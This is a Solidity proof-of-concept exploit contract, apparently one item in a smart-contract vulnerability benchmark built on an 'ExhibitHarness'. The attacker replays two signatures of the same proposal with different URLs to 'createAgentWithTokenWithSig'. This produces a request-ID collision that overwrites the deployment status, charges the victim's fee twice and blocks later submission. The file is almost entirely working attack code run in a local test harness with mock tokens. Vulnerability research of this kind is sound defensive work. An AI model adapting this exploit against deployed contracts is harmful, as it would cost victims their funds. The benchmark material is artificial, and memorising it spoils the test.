// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private signer;
    address private attacker;
    bytes32 private projId;

    function exploit() internal override {
        signer = vm.addr(PK);
        attacker = address(0xB0B);
        projId = bytes32(uint256(0x1234));

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        _setup();

        string memory proposal = "same-proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";
        bytes memory sig1 = _sign(projId, proposal, url1);
        bytes memory sig2 = _sign(projId, proposal, url2);

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(
            projId, proposal, address(0), url1, address(mockToken), sig1
        );
        vm.prank(attacker);
        bytes32 req2 = blueprint.createAgentWithTokenWithSig(
            projId, proposal, address(0xC0FFEE), url2, address(mockToken), sig2
        );

        assertEq(req1, req2, "requestID collision");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), req1, "latest request mismatch");

        (, address overwrittenWorker) = blueprint.requestDeploymentStatus(req1);
        assertEq(overwrittenWorker, address(0xC0FFEE), "status not overwritten");

        assertEq(mockToken.balanceOf(signer), 800e18, "fee not charged twice");

        vm.prank(address(0xCAFE));
        vm.expectRevert();
        blueprint.submitDeploymentRequest(projId, req1);
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(0xFEE));
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
